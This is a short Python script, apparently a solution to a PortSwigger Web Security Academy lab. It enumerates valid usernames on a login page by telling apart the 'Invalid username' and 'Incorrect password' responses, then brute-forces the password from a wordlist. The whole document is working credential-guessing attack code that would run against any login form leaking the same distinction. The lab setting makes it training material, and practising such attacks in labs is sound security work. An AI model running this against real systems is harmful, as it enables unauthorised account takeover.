"""
Task Description: Perform username enumeration based on the return response.

Script Description: This script performs username enumeration based on the server's login response.
        The response indicates whether the username or password is incorrect, allowing us to enumerate valid usernames and passwords:
        - If the username is invalid, the response is "Invalid username".
        - If the username is valid but the password is incorrect, the response is "Incorrect password".
        This distinction makes it possible to identify valid usernames and subsequently brute-force passwords for those usernames.        
"""

import requests

url = "https://0af7008803428d5680d2f39b00a700b9.web-security-academy.net/login"

session = requests.Session()

def username_bruteforcer():
    with open("usernames.txt", "r") as f:
        for line in f:
            username = line.strip()
            data = {"username": username, "password": "randompassword"}
            response = session.post(url, data=data)
            if "Invalid username" not in response.text:
                print(f"Valid username found: {username}")
                return username
    print("No valid username found.")
    return None

def password_bruteforcer(username):
    with open("passwords.txt", "r") as f:
        for line in f:
            password = line.strip()
            data = {"username": username, "password": password}
            response = session.post(url, data=data)
            if "Incorrect password" not in response.text:
                print(f"Valid password found: {password}")
                return password
    print("No valid password found.")
    return None

if __name__ == "__main__":
    print("Starting username bruteforce...")
    valid_username = username_bruteforcer()
    if valid_username:
        print("Starting password bruteforce...")
        valid_password = password_bruteforcer(valid_username)
        if valid_password:
            print(f"Credentials found: {valid_username}:{valid_password}")
        else:
            print("Password not found.")
    else:
        print("Username not found.")
        